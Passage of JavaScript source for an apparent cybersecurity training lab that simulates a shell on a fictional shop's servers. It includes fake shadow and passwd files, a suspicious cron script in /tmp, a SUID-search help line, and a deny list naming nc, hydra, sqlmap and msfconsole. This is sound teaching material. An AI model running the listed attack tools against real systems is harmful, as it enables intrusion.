On9pB3zjP6ER8HyX6PLLkBgH1V74p42bUfVLq1S8RfE8oc0JeDFqixXHgdKhGNpr
TMXfqUVg8h+bqmuKaBampnvRelWooB3ceB1+cNdFKHNqTI3Jroa0TXzmIZlE8DDr
Xs7ln+Xx23/t6RsFWpch9znWQgO94dYu5E88NCtoFRQPaMCArn25uZvgDHCbELZ5
b3fhAIYbgjnCArRECfj6jupeyC/lV3LM/BB9We/PmX3j5mAdNsrLC8+I0aAvVCaZ
ePTAfqPYnW91xqpKTLtS3utaCQVIo5TbJCZzGw1nA4Sfc6Seu1CUQKrRyYHN7lFc
W6bu0Iqh3Wl3xE/sOegEetaHnm38EQsOYX+nfOoqu9AyEKtijBhBAC/0R0mn4Kkq
PRUo/VIcuu+8lApTnmQy2Th474qvLPRHqsbx3QTjCX5uRE76LnoRGdZRpf/HCwqo
FlMD1Q2MC+U8zI31x6IPAg0GbZ3LjAclpAmJeGD17nQ9
-----END CERTIFICATE-----
`;

const ROBOTS = `User-agent: *
Disallow: /admin
Disallow: /backup/
`;

const SHOP_HOME = `<!doctype html>
<html><head><title>TundeMart | Fresh groceries delivered</title></head>
<body><h1>TundeMart</h1>
<p>Rice, beans, garri and more, delivered across Lagos.</p>
<a href="/login">Staff login</a>
</body></html>
`;

const SHOP_LOGIN = `<!doctype html>
<html><head><title>TundeMart staff login</title></head>
<body><h1>Staff login</h1>
<form method="post" action="/login">
  <input name="username"> <input name="password" type="password">
  <button>Log in</button>
</form>
</body></html>
`;

// Staging's login form carries a hidden anti-forgery token tied to staging's session cookie (Module 10).
const STAGING_CSRF = 'HQBD-Qak9acSs4dQoL5rY7Mp56wtZ1gL';
const STAGING_LOGIN = SHOP_LOGIN.replace('<form method="post" action="/login">\n', `<form method="post" action="/login">\n  <input type="hidden" name="csrf_token" value="${STAGING_CSRF}">\n`);
const CSRF_FAILED = `<!doctype html>
<html><head><title>403 Forbidden</title></head>
<body><h1>403 Forbidden</h1>
<p>CSRF check failed: the form token is missing or does not match your session.</p>
</body></html>
`;

const LOGIN_FAILED = `<!doctype html>
<html><head><title>TundeMart staff login</title></head>
<body><h1>Staff login</h1>
<p>Wrong user name or password.</p>
</body></html>
`;

const PASSWD_LAB = 'root:x:0:0:root:/root:/bin/bash\nanalyst:x:1000:1000:CyberQuest analyst,,,:/home/analyst:/bin/bash\n';

const PASSWD_WEB01 = `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
syslog:x:104:110::/home/syslog:/usr/sbin/nologin
mysql:x:112:118:MySQL Server,,,:/nonexistent:/bin/false
chidi:x:1000:1000:Chidi Okafor,,,:/home/chidi:/bin/bash
analyst:x:1001:1001:CyberQuest analyst,,,:/home/analyst:/bin/bash
emeka:x:1002:1002:Emeka Eze (left Jan 2026),,,:/home/emeka:/bin/bash
`;

const GROUP_WEB01 = `root:x:0:
adm:x:4:syslog,analyst
www-data:x:33:
sudo:x:27:chidi
shadow:x:42:
chidi:x:1000:
analyst:x:1001:
emeka:x:1002:
`;

const SHADOW = `root:$y$j9T$Qm1...:19790:0:99999:7:::
chidi:$y$j9T$7rB...:19790:0:99999:7:::
analyst:$y$j9T$e2K...:20520:0:99999:7:::
emeka:$y$j9T$Lw4...:19700:0:99999:7:::
`;

const OS_RELEASE = `PRETTY_NAME="Ubuntu 22.04.4 LTS"
NAME="Ubuntu"
VERSION_ID="22.04"
VERSION="22.04.4 LTS (Jammy Jellyfish)"
ID=ubuntu
`;

const SYSLOG = `Mar 12 08:00:11 web01 systemd[1]: Started A high performance web server and a reverse proxy server.
Mar 12 08:00:12 web01 systemd[1]: Started MySQL Community Server.
Mar 12 09:10:00 web01 CRON[1418]: (www-data) CMD (/tmp/.cache/update.sh)
Mar 12 09:12:30 web01 kernel: [UFW ALLOW] OUT=eth0 SRC=10.10.0.21 DST=198.51.100.23 PROTO=TCP DPT=80
`;

// ---------------------------------------------------------------------------------------------
// Machines
// ---------------------------------------------------------------------------------------------
const STD_DIRS = ['/bin', '/boot', '/dev', '/etc', '/home', '/lib', '/media', '/mnt', '/opt', '/proc', '/run', '/sbin', '/srv', '/sys', '/tmp', '/usr', '/usr/bin', '/usr/local', '/usr/local/bin', '/var', '/var/log'];

function baseFs() {
  const fs = {};
  fs['/'] = { d: true, mode: 0o755, user: 'root', group: 'root' };
  for (const p of STD_DIRS) fs[p] = { d: true, mode: p === '/tmp' ? 0o1777 : 0o755, user: 'root', group: 'root' };
  fs['/root'] = { d: true, mode: 0o700, user: 'root', group: 'root' };
  for (const b of ['ls', 'cat', 'grep', 'bash', 'python3', 'curl']) fs['/usr/bin/' + b] = { mode: 0o755, user: 'root', group: 'root', size: 142312 };
  return fs;
}

function file(text, mode = 0o644, user = 'root', group = 'root', date = 'Mar 10 14:22') {
  return { text, mode, user, group, date };
}
function dir(mode = 0o755, user = 'root', group = 'root', date = 'Mar 10 14:22') {
  return { d: true, mode, user, group, date };
}

function labFs() {
  const fs = baseFs();
  Object.assign(fs, {
    '/home/analyst': dir(0o750, 'analyst', 'analyst', 'Mar 12 09:20'),
    '/home/analyst/scope.txt': file(SCOPE_TXT, 0o640, 'analyst', 'analyst', 'Mar 10 16:05'),
    '/home/analyst/roe.txt': file(ROE_TXT, 0o640, 'analyst', 'analyst', 'Mar 10 16:05'),
    '/home/analyst/notes.txt': file(NOTES_TXT, 0o640, 'analyst', 'analyst', 'Mar 12 09:20'),
    '/home/analyst/test-accounts.txt': file(TEST_ACCOUNTS, 0o640, 'analyst', 'analyst', 'Mar 11 17:30'),
    '/home/analyst/evidence': dir(0o750, 'analyst', 'analyst', 'Mar 12 09:30'),
    '/home/analyst/evidence/auth.log': file(AUTH_LOG, 0o640, 'analyst', 'analyst', 'Mar 12 09:30'),
    '/home/analyst/evidence/access.log': file(ACCESS_LOG, 0o640, 'analyst', 'analyst', 'Mar 12 09:30'),
    '/home/analyst/evidence/admin-2026-03-04.log': file(ADMIN_LOG, 0o640, 'analyst', 'analyst', 'Mar  5 10:12'),
    '/home/analyst/evidence/orders-api.log': file(ORDERS_LOG, 0o640, 'analyst', 'analyst', 'Mar  2 11:40'),
    '/home/analyst/evidence/web-0307.csv': file(WEB_0307_CSV, 0o640, 'analyst', 'analyst', 'Mar  7 10:20'),
    '/home/analyst/evidence/access-0307.log': file(ACCESS_0307_LOG, 0o640, 'analyst', 'analyst', 'Mar  7 10:20'),
    '/home/analyst/evidence/alerts.json': file(ALERTS_JSON, 0o640, 'analyst', 'analyst', 'Mar 12 09:30'),
    '/home/analyst/evidence/flows.csv': file(FLOWS_CSV, 0o640, 'analyst', 'analyst', 'Mar 12 09:30'),
    '/home/analyst/evidence/inventory.csv': file(INVENTORY_CSV, 0o640, 'analyst', 'analyst', 'Mar 11 11:02'),
    '/home/analyst/evidence/ct-search.txt': file(CT_SEARCH, 0o640, 'analyst', 'analyst', 'Mar 11 11:40'),
    '/home/analyst/evidence/suspicious-sms.txt': file(SMS_TXT, 0o640, 'analyst', 'analyst', 'Mar 11 15:12'),
    '/home/analyst/evidence/dns.log': file(DNS_LOG, 0o640, 'analyst', 'analyst', 'Mar 12 08:50'),
    '/home/analyst/evidence/intel-bulletin.txt': file(INTEL_TXT, 0o640, 'analyst', 'analyst', 'Mar 12 08:35'),
    '/home/analyst/evidence/dhcp-leases.csv': file(DHCP_LEASES, 0o640, 'analyst', 'analyst', 'Mar 12 08:50'),
    '/var/lib': dir(),
    '/var/lib/dhcp': dir(),
    '/var/lib/dhcp/dhclient.leases': file(DHCLIENT_LEASES, 0o644, 'root', 'root', 'Mar 12 08:05'),
    '/home/analyst/downloads': dir(0o750, 'analyst', 'analyst', 'Mar 11 10:00'),
    '/home/analyst/downloads/pos-update.bin': file(POS_UPDATE, 0o644, 'analyst', 'analyst', 'Mar 11 10:00'),
    '/home/analyst/downloads/pos-update.bin.sha256': file(sha256Hex(POS_UPDATE) + '  pos-update.bin\n', 0o644, 'analyst', 'analyst', 'Mar 11 10:00'),
    '/home/analyst/downloads/pos-update-mirror.bin': file(POS_MIRROR, 0o644, 'analyst', 'analyst', 'Mar 11 10:01'),
    '/etc/hosts': file('127.0.0.1   localhost\n10.10.0.5   lab-ws\n'),
    '/etc/resolv.conf': file('nameserver 10.10.0.1\nsearch tundemart.internal\n'),
    '/etc/os-release': file(OS_RELEASE),
    '/etc/passwd': file(PASSWD_LAB),
  });
  return fs;
}

function web01Fs() {
  const fs = baseFs();
  Object.assign(fs, {
    '/home/analyst': dir(0o750, 'analyst', 'analyst', 'Mar 11 17:00'),
    '/home/analyst/readme.txt': file(WEB01_README, 0o644, 'analyst', 'analyst', 'Mar 11 17:00'),
    '/home/chidi': dir(0o750, 'chidi', 'chidi'),
    '/home/emeka': dir(0o750, 'emeka', 'emeka', 'Jan 30 17:45'),
    '/etc/passwd': file(PASSWD_WEB01),
    '/etc/group': file(GROUP_WEB01),
    '/etc/shadow': file(SHADOW, 0o640, 'root', 'shadow'),
    '/etc/sudoers': file('# only root can read this file\n', 0o440),
    '/etc/hosts': file('127.0.0.1   localhost\n10.10.0.21  web01 shop.tundemart.internal\n'),
    '/etc/os-release': file(OS_RELEASE),
    '/etc/crontab': file(CRONTAB),
    '/etc/ssh': dir(),
    '/etc/ssh/sshd_config': file(SSHD_CONFIG),
    '/etc/nginx': dir(),
    '/etc/nginx/sites-enabled': dir(),
    '/etc/nginx/sites-enabled/shop': file(NGINX_SITE),
    '/etc/ssl': dir(),
    '/etc/ssl/certs': dir(),
    '/etc/ssl/certs/shop.crt': file(SHOP_CRT, 0o644, 'root', 'root', 'Mar 28  2025'),
    '/etc/ssl/private': dir(0o710, 'root', 'ssl-cert', 'Mar 28  2025'),
    '/etc/ssl/private/shop.key': { mode: 0o640, user: 'root', group: 'ssl-cert', size: 1704, date: 'Mar 28  2025' },
    '/usr/local/bin/backup.sh': file(BACKUP_SH, 0o777, 'root', 'root', 'Feb  2 11:30'),
    '/tmp/.cache': dir(0o777, 'chidi', 'chidi', 'Nov 20 16:40'),
    '/tmp/.cache/update.sh': file(UPDATE_SH, 0o777, 'chidi', 'chidi', 'Mar 12 09:09'),
    '/var/log/auth.log': file(AUTH_LOG, 0o640, 'syslog', 'adm', 'Mar 12 09:10'),
    '/var/log/syslog': file(SYSLOG, 0o640, 'syslog', 'adm', 'Mar 12 09:12'),
    '/var/log/nginx': dir(),
    '/var/log/nginx/access.log': file(ACCESS_LOG, 0o640, 'www-data', 'adm', 'Mar 12 09:08'),
    '/var/www': dir(),
    '/var/www/html': dir(0o755, 'www-data', 'www-data'),
    '/var/www/html/index.html': file(SHOP_HOME, 0o644, 'www-data', 'www-data'),
    '/var/www/html/robots.txt': file(ROBOTS, 0o644, 'www-data', 'www-data'),
    '/var/www/html/.env': file(ENV_FILE, 0o644, 'www-data', 'www-data', 'Jan 15 10:12'),
    '/var/www/html/uploads': dir(0o777, 'www-data', 'www-data'),
    '/var/backups': dir(),
    '/var/backups/shop.sql': { mode: 0o600, user: 'root', group: 'root', size: 4823011, date: 'Mar 12 02:30' },
    '/opt/tools': dir(),
    '/opt/tools/logviewer': { mode: 0o4755, user: 'root', group: 'root', size: 18744, date: 'Nov  4  2025' },
  });
  for (const b of ['passwd', 'sudo', 'su', 'mount', 'umount', 'chsh', 'newgrp', 'gpasswd']) fs['/usr/bin/' + b] = { mode: 0o4755, user: 'root', group: 'root', size: 59976 };
  return fs;
}

// Network: the lab resolver (10.10.0.1) answers these names. Public names are a recorded copy.
const DNS = {
  'shop.tundemart.internal': { A: ['10.10.0.21'] },
  'web01.tundemart.internal': { A: ['10.10.0.21'] },
  'web01': { A: ['10.10.0.21'] },
  'staging.tundemart.internal': { A: ['10.10.0.22'] },
  'db.tundemart.internal': { A: ['10.10.0.31'] },
  'files.tundemart.internal': { A: ['10.10.0.41'] },
  'pos.tundemart.internal': { A: ['10.10.0.50'] },
  'gw.tundemart.internal': { A: ['10.10.0.1'] },
  'lab-ws.tundemart.internal': { A: ['10.10.0.5'] },
  'lab-ws': { A: ['10.10.0.5'] },
  'localhost': { A: ['127.0.0.1'] },
  'tundemart.example': { A: ['192.0.2.10'], MX: ['10 mail.tundemart.example.'], TXT: ['"v=spf1 mx -all"'], NS: ['ns1.dnshost.example.', 'ns2.dnshost.example.'] },
  'www.tundemart.example': { A: ['192.0.2.10'] },
  'mail.tundemart.example': { A: ['192.0.2.20'] },
  'vpn.tundemart.example': { A: ['192.0.2.40'] },
  'staging-old.tundemart.example': { A: ['192.0.2.30'] },
  '_dmarc.tundemart.example': { TXT: ['"v=DMARC1; p=reject; rua=mailto:dmarc@tundemart.example"'] },
  'tundemart-staff-login.example': { A: ['203.0.113.80'] },
};
const PTR = { '10.10.0.21': 'shop.tundemart.internal.', '10.10.0.22': 'staging.tundemart.internal.', '10.10.0.31': 'db.tundemart.internal.', '10.10.0.41': 'files.tundemart.internal.', '10.10.0.50': 'pos.tundemart.internal.', '10.10.0.1': 'gw.tundemart.internal.', '10.10.0.5': 'lab-ws.tundemart.internal.' };
const NAME_OF = { '10.10.0.21': 'shop.tundemart.internal', '10.10.0.22': 'staging.tundemart.internal', '10.10.0.31': 'db.tundemart.internal', '10.10.0.41': 'files.tundemart.internal', '10.10.0.50': 'pos.tundemart.internal', '10.10.0.1': 'gw.tundemart.internal', '10.10.0.5': 'lab-ws.tundemart.internal' };
const IN_SCOPE = new Set(['10.10.0.21', '10.10.0.22', '10.10.0.31', '10.10.0.41']);
const PUBLIC_OK = new Set(['www.tundemart.example', 'tundemart.example']);

const PORTS = {
  '10.10.0.21': [
    [22, 'ssh', 'OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)'],
    [80, 'http', 'nginx 1.18.0 (Ubuntu)'],
    [443, 'ssl/http', 'nginx 1.18.0 (Ubuntu)'],
    [3306, 'mysql', 'MySQL 8.0.32-0ubuntu0.22.04.2'],
    [8080, 'http', 'SimpleHTTPServer 0.6 (Python 3.10.12)'],
  ],
  '10.10.0.22': [
    [22, 'ssh', 'OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)'],
    [80, 'http', 'nginx'],
    [443, 'ssl/http', 'nginx'],
  ],
  '10.10.0.31': [
    [22, 'ssh', 'OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)'],
    [3306, 'mysql', 'MySQL 8.0.32-0ubuntu0.22.04.2'],
  ],
  '10.10.0.41': [
    [21, 'ftp', 'FileZilla ftpd 0.9.60 beta'],
    [135, 'msrpc', 'Microsoft Windows RPC'],
    [445, 'microsoft-ds', 'Microsoft Windows Server 2016 microsoft-ds'],
    [3389, 'ms-wbt-server', 'Microsoft Terminal Services'],
  ],
};

const HOSTS = {
  lab: { name: 'lab-ws', fqdn: 'lab-ws.tundemart.internal', ip: '10.10.0.5', mac: '02:42:0a:0a:00:05', uid: 1000, groups: ['analyst'], fs: labFs, sudo: [] },
  web01: { name: 'web01', fqdn: 'shop.tundemart.internal', ip: '10.10.0.21', mac: '02:42:0a:0a:00:15', uid: 1001, groups: ['analyst', 'adm'], fs: web01Fs, sudo: ['ufw', 'tcpdump', 'systemctl'] },
};

const UFW_RULES = [
  { to: '22/tcp', action: 'ALLOW IN', from: 'Anywhere' },
  { to: '80/tcp', action: 'ALLOW IN', from: 'Anywhere' },
  { to: '443/tcp', action: 'ALLOW IN', from: 'Anywhere' },
  { to: '3306/tcp', action: 'ALLOW IN', from: 'Anywhere' },
  { to: '8080/tcp', action: 'ALLOW IN', from: 'Anywhere' },
];

const NOW = 'Thu Mar 12 09:15:42 WAT 2026';
const TODO_TXT = `TODO (Chidi)
[x] send the old database dump to the design agency for the new site
[ ] stop this python server once they have downloaded it
[ ] remove emeka's account (he left in January)
[ ] move the database password out of .env
`;
const NOTE = 'lab: ';

// ---------------------------------------------------------------------------------------------
// Help text
// ---------------------------------------------------------------------------------------------
const MAN = {
  help: 'list the commands this lab understands',
  pwd: 'print the folder you are in (print working directory)',
  ls: 'list files: ls, ls -l (details), ls -a (hidden files too), ls -la',
  cd: 'change folder: cd evidence, cd .., cd ~, cd /etc',
  cat: 'print a whole file: cat scope.txt',
  head: 'print the first lines of a file: head -n 5 file',
  tail: 'print the last lines of a file: tail -n 5 file',
  file: 'guess what kind of data a file holds',
  find: 'search for files: find / -perm -4000 -type f 2>/dev/null, find . -name "*.log"',
  chmod: 'change permissions: chmod 640 notes.txt, chmod o-r notes.txt',
  chown: 'change the owner of a file (only root may do this)',
  sha256sum: 'print the SHA-256 fingerprint of a file; -c checks a list of fingerprints',
  base64: 'encode text as Base64, or decode it with -d (this is encoding, not encryption)',
  grep: 'find lines that match: grep -i "failed" file; -c counts, -v inverts, -n numbers, -o only the match, -E extended patterns, -r whole folders',
  wc: 'count lines, words and bytes: wc -l file',
  sort: 'sort lines; -n numbers, -r reverse, -u unique',
  uniq: 'merge repeated neighbouring lines; -c counts them (sort first)',
  cut: 'pick columns: cut -d, -f2 file.csv',
  awk: "print fields: awk '{print $1}' file, awk -F, '{print $2}' file.csv",
  echo: 'print text',
  whoami: 'print your user name',
  id: 'print your user and group numbers',
  groups: 'print the groups you belong to',
  hostname: 'print the machine name; -I prints its address',
  uname: 'print the operating system; -a for everything',
  date: 'print the date and time',
  ps: 'list running programs: ps aux',
  ss: 'list network sockets: ss -tuln (listening), ss -tun (connections)',
  netstat: 'older name for ss',
  systemctl: 'manage services: systemctl status nginx, systemctl list-units --type=service',
  last: 'list recent logins',
  w: 'show who is logged in right now',
  who: 'show who is logged in right now',
  history: 'list the commands you typed in this terminal',
  clear: 'clear the screen',
  ip: 'network settings: ip addr, ip route, ip neigh',
  ifconfig: 'older way to show network settings',
  ping: 'check whether a machine answers: ping -c 2 shop.tundemart.internal',
  traceroute: 'show the path packets take to a machine',
  dig: 'ask DNS about a name: dig shop.tundemart.internal, dig +short tundemart.example MX',
  nslookup: 'ask DNS about a name (simpler output)',
  host: 'ask DNS about a name (one line answers)',
  whois: 'look up who registered a domain or owns an address',
  curl: 'fetch a web page: curl -I url (headers only), curl -i url (headers and body)',
  openssl: 'cryptography toolkit: openssl dgst -sha256 FILE (fingerprint; add -hmac KEY for a keyed one), openssl rand -hex 32 (random bytes), openssl s_client -connect HOST:443 -brief (TLS version and certificate)',
  nmap: 'scan an in-scope machine for open ports: nmap -sV shop.tundemart.internal',
  ssh: 'log in to another machine: ssh web01',
  tcpdump: 'watch network packets (needs sudo): sudo tcpdump -n -c 5',
  sudo: 'run one command as the administrator, if you are allowed: sudo -l lists what you may run',
  ufw: 'the firewall (needs sudo): sudo ufw status verbose, or sudo ufw status numbered to see the order rules are checked in',
  apt: 'software packages: apt list --upgradable',
  crontab: 'scheduled jobs: crontab -l',
  man: 'show help for a command: man grep',
  exit: 'leave a machine you reached with ssh',
};

const HELP = `Lab terminal commands (type man <command> for a short explanation)
  Files    pwd  ls  cd  cat  head  tail  file  find  chmod  chown  sha256sum  base64
  Text     grep  wc  sort  uniq  cut  awk  echo
  System   whoami  id  groups  hostname  uname  date  ps  ss  systemctl  last  w  history  clear
  Network  ip  ifconfig  ping  traceroute  dig  nslookup  host  whois  curl  nmap  ssh  tcpdump  openssl
  Admin    sudo  ufw  apt  crontab
Pipes work, for example: grep "Failed password" evidence/auth.log | wc -l
Use the arrow keys to repeat earlier commands.
Everything here is simulated for training. Nothing leaves this page.
`;

// ---------------------------------------------------------------------------------------------
// The shell
// ---------------------------------------------------------------------------------------------
export function createLabShell({ host = 'lab' } = {}) {
  if (!HOSTS[host]) host = 'lab';
  const machines = {};
  const getMachine = (id) => {
    if (!machines[id]) machines[id] = { id, fs: HOSTS[id].fs(), cwd: '/home/analyst', prev: '/home/analyst', ufw: UFW_RULES.map((r) => ({ ...r })) };
    return machines[id];
  };
  const stack = [host];
  const history = [];
  const sh = {
    get host() {
      return stack[stack.length - 1];
    },
    get machine() {
      return getMachine(sh.host);
    },
    history,
    stack,
  };

  return {
    prompt() {
      const m = sh.machine;
      const home = '/home/analyst';
      const where = m.cwd === home ? '~' : m.cwd.startsWith(home + '/') ? '~' + m.cwd.slice(home.length) : m.cwd;
      return `analyst@${HOSTS[sh.host].name}:${where}$`;
    },
    get host() {
      return sh.host;
    },
    run(line) {
      const text = String(line ?? '').trim();
      if (!text) return done('', '', 0);
      history.push(text);
      return execute(sh, text);
    },
  };
}

/** For the validator: run every line of a shell block and list the ones the lab cannot do. */
export function checkShellLines(lines, { host = 'lab' } = {}) {
  const shell = createLabShell({ host });
  const problems = [];
  for (const line of lines) {
    if (!line.trim()) continue;
    const res = shell.run(line);
    const said = res.output.trim().split('\n').pop();
    if (res.unsupported) problems.push({ line, message: said });
    else if (/No such file or directory|cannot access|Temporary failure in name resolution|No manual entry/.test(res.output)) {
      // Permission denied and scope refusals can be lessons; a missing file is a typo.
      problems.push({ line, message: said });
    }
  }
  return problems;
}

export const LAB_HOSTS = Object.keys(HOSTS);

function result(stdout = '', stderr = '', code = 0, extra = {}) {
  return { stdout, stderr, code, ...extra };
}
const fail = (msg, code = 1) => result('', msg.endsWith('\n') ? msg : msg + '\n', code);
const unsupported = (msg) => result('', NOTE + msg + '\n', 2, { unsupported: true });

function execute(sh, text) {
  const lexed = tokenize(text, sh);
  if (lexed.unsupported) return done('', NOTE + lexed.unsupported + '\n', 2, { unsupported: true });
  if (lexed.error) return done('', 'bash: ' + lexed.error + '\n', 2);
  const segments = [[]];
  let quiet = false;
  for (const t of lexed.tokens) {
    if (typeof t === 'object' && t.op === '|') segments.push([]);
    else if (typeof t === 'object' && t.op === 'quiet') quiet = true;
    else segments[segments.length - 1].push(t);
  }
  if (segments.some((s) => !s.length)) return done('', "bash: syntax error near unexpected token `|'\n", 2);
  let stdin = null;
  let errors = '';
  let last = result();
  let flagged = false;
  for (const argv of segments) {
    last = runCommand(sh, expandGlobs(sh, argv), stdin, quiet);
    if (last.unsupported) flagged = true;
    if (last.stderr && !quiet) errors += last.stderr;
    else if (last.stderr && quiet && last.unsupported) errors += last.stderr;
    stdin = last.stdout;
    if (last.clear) return done('', '', 0, { clear: true });
  }
  return done(last.stdout || '', errors, last.code, { unsupported: flagged });
}

function done(stdout, stderr, code, extra = {}) {
  return { output: stderr + stdout, stdout, stderr, code, ...extra };
}

function tokenize(line, sh) {
  const tokens = [];
  let cur = '';
  let has = false;
  let quote = null;
  const env = { USER: 'analyst', HOME: '/home/analyst', PWD: sh.machine.cwd, HOSTNAME: HOSTS[sh.host].name, SHELL: '/bin/bash' };
  const push = () => {
    if (has) tokens.push(cur);
    cur = '';
    has = false;
  };
  for (let i = 0; i < line.length; i++) {
    const c = line[i];
    if (quote === "'") {
      if (c === "'") quote = null;
      else cur += c;
      continue;
    }
    if (c === '$' && /[A-Z_]/.test(line[i + 1] || '')) {
      const m = /^[A-Z_]+/.exec(line.slice(i + 1));
      cur += env[m[0]] ?? '';
      has = true;
      i += m[0].length;
      continue;
    }
    if (quote === '"') {
      if (c === '"') quote = null;
      else if (c === '\\' && /["\\$`]/.test(line[i + 1] || '')) cur += line[++i];
      else cur += c;
      continue;
    }
    if (c === "'" || c === '"') {
      quote = c;
      has = true;
      continue;
    }
    if (c === '\\' && i + 1 < line.length) {
      cur += line[++i];
      has = true;
      continue;
    }
    if (/\s/.test(c)) {
      push();
      continue;
    }
    if (c === '|') {
      if (line[i + 1] === '|') return { unsupported: 'the || operator is not available in this lab. Run one command at a time.' };
      push();
      tokens.push({ op: '|' });
      continue;
    }
    if (c === '>' && cur === '2' && has) {
      const m = /^>\s*\/dev\/null/.exec(line.slice(i));
      if (!m) return { unsupported: 'only 2>/dev/null redirection is available in this lab.' };
      cur = '';
      has = false;
      tokens.push({ op: 'quiet' });
      i += m[0].length - 1;
      continue;
    }
    if (c === '>' || c === '<') return { unsupported: 'saving output to files with > is not available in this lab. Read the output on screen instead.' };
    if (c === ';' || c === '&') return { unsupported: 'run one command at a time in this lab (; and && are not available).' };
    if (c === '`' || (c === '$' && line[i + 1] === '(')) return { unsupported: 'command substitution is not available in this lab.' };
    cur += c;
    has = true;
  }
  if (quote) return { error: 'unexpected end of line: a quote was opened but never closed' };
  push();
  return { tokens };
}

function expandGlobs(sh, argv) {
  const out = [];
  argv.forEach((a, i) => {
    if (i === 0 || !/[*?]/.test(a) || a.startsWith('-') || ['grep', 'find', 'awk', 'echo'].includes(argv[0])) {
      out.push(a);
      return;
    }
    const m = sh.machine;
    const slash = a.lastIndexOf('/');
    const dirPart = slash >= 0 ? a.slice(0, slash) || '/' : '.';
    const pat = slash >= 0 ? a.slice(slash + 1) : a;
    const dirPath = resolvePath(m, dirPart);
    const re = globRe(pat);
    const names = children(m.fs, dirPath).filter((n) => re.test(n) && (!n.startsWith('.') || pat.startsWith('.')));
    if (!names.length) out.push(a);
    else for (const n of names.sort()) out.push(slash >= 0 ? (a.slice(0, slash + 1) + n) : n);
  });
  return out;
}

function globRe(pat) {
  return new RegExp('^' + pat.replace(/[.+^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*').replace(/\?/g, '.') + '$');
}

// ---------------------------------------------------------------------------------------------
// File system helpers
// ---------------------------------------------------------------------------------------------
function resolvePath(m, p) {
  let path = String(p || '.');
  if (path === '~' || path.startsWith('~/')) path = '/home/analyst' + path.slice(1);
  if (!path.startsWith('/')) path = (m.cwd === '/' ? '' : m.cwd) + '/' + path;
  const parts = [];
  for (const part of path.split('/')) {
    if (!part || part === '.') continue;
    if (part === '..') parts.pop();
    else parts.push(part);
  }
  return '/' + parts.join('/');
}

function children(fs, dirPath) {
  const prefix = dirPath === '/' ? '/' : dirPath + '/';
  const out = [];
  for (const k of Object.keys(fs)) {
    if (k === dirPath || !k.startsWith(prefix)) continue;
    const rest = k.slice(prefix.length);
    if (rest && !rest.includes('/')) out.push(rest);
  }
  return out.sort((a, b) => a.replace(/^\./, '').localeCompare(b.replace(/^\./, '')));
}

function who(sh, asRoot) {
  const h = HOSTS[sh.host];
  return asRoot ? { name: 'root', root: true, groups: ['root'] } : { name: 'analyst', root: false, groups: h.groups };
}

function allowed(node, user, bit) {
  if (user.root) return true;
  const mode = node.mode;
  if (node.user === user.name) return !!(mode & (bit << 6));
  if (user.groups.includes(node.group)) return !!(mode & (bit << 3));
  return !!(mode & bit);
}
const R = 4;
const W = 2;
const X = 1;

function canEnter(m, path, user) {
  // Every folder on the way must allow entry (x).
  const parts = path.split('/').filter(Boolean);
  let cur = '';
  for (let i = 0; i < parts.length; i++) {
    const parent = m.fs[cur || '/'];
    if (parent && !allowed(parent, user, X)) return false;
    cur += '/' + parts[i];
  }
  return true;
}

function readFile(m, p, user, cmd) {
  const path = resolvePath(m, p);
  const node = m.fs[path];
  if (!node) return { err: `${cmd}: ${p}: No such file or directory` };
  if (!canEnter(m, path, user)) return { err: `${cmd}: ${p}: Permission denied` };
  if (node.d) return { err: `${cmd}: ${p}: Is a directory` };
  if (!allowed(node, user, R)) return { err: `${cmd}: ${p}: Permission denied` };
  if (node.text === undefined) return { text: '\u0000ELF binary data\n', binary: true };
  return { text: node.text };
}

function sizeOf(node) {
  if (node.d) return 4096;
  if (node.size) return node.size;
  return utf8(node.text || '').length;
}

function modeString(node) {
  const m = node.mode;
  const t = node.d ? 'd' : '-';
  const trip = (bits, special, sch) => {
    const r = bits & 4 ? 'r' : '-';
    const w = bits & 2 ? 'w' : '-';
    let x = bits & 1 ? 'x' : '-';
    if (special) x = bits & 1 ? sch : sch.toUpperCase();
    return r + w + x;
  };
  return t + trip((m >> 6) & 7, m & 0o4000, 's') + trip((m >> 3) & 7, m & 0o2000, 's') + trip(m & 7, m & 0o1000, 't');
}

function longList(entries) {
  const rows = entries.map(([name, node]) => [modeString(node), node.d ? '2' : '1', node.user, node.group, String(sizeOf(node)), node.date || 'Mar 10 14:22', name]);
  const w = [0, 1, 2, 3, 4].map((i) => Math.max(...rows.map((r) => r[i].length)));
  return rows.map((r) => `${r[0]} ${r[1].padStart(w[1])} ${r[2].padEnd(w[2])} ${r[3].padEnd(w[3])} ${r[4].padStart(w[4])} ${r[5]} ${r[6]}`).join('\n');
}

function parseFlags(args, known) {
  // Splits "-la" style flags. Returns { flags:Set, rest:[], bad }.
  const flags = new Set();
  const rest = [];
  let bad = null;
  for (const a of args) {
    if (/^-[a-zA-Z]+$/.test(a)) {
      for (const ch of a.slice(1)) {
        if (!known.includes(ch)) bad = bad || '-' + ch;
        flags.add(ch);
      }
    } else rest.push(a);
  }
  return { flags, rest, bad };
}

// ---------------------------------------------------------------------------------------------
// Commands
// ---------------------------------------------------------------------------------------------
function runCommand(sh, argv, stdin, quiet, asRoot = false) {
  const [cmd, ...args] = argv;
  const fn = COMMANDS[cmd];
  if (!fn) {
    if (/^(python3?|pip3?)$/.test(cmd)) return result('', NOTE + 'Python runs in the code blocks on this page, not in this terminal.\n', 0);
    if (['vi', 'vim', 'nano', 'emacs'].includes(cmd)) return result('', NOTE + 'text editors are not available here. Use cat, head or grep to read files.\n', 0);
    if (['rm', 'mv', 'cp', 'mkdir', 'touch', 'kill', 'reboot', 'shutdown', 'wget', 'nc', 'telnet', 'ftp', 'hydra', 'sqlmap', 'msfconsole'].includes(cmd)) {
      return unsupported(`${cmd} is not part of this lab. This lab is for looking and learning, so commands that change, attack or delete things are left out.`);
    }
    return result('', `bash: ${cmd}: command not found\n${NOTE}type help to see the commands this lab understands.\n`, 127, { unsupported: true });
  }
  if (args.includes('--help')) return result(`${cmd}: ${MAN[cmd] || 'no help available'}\n`);
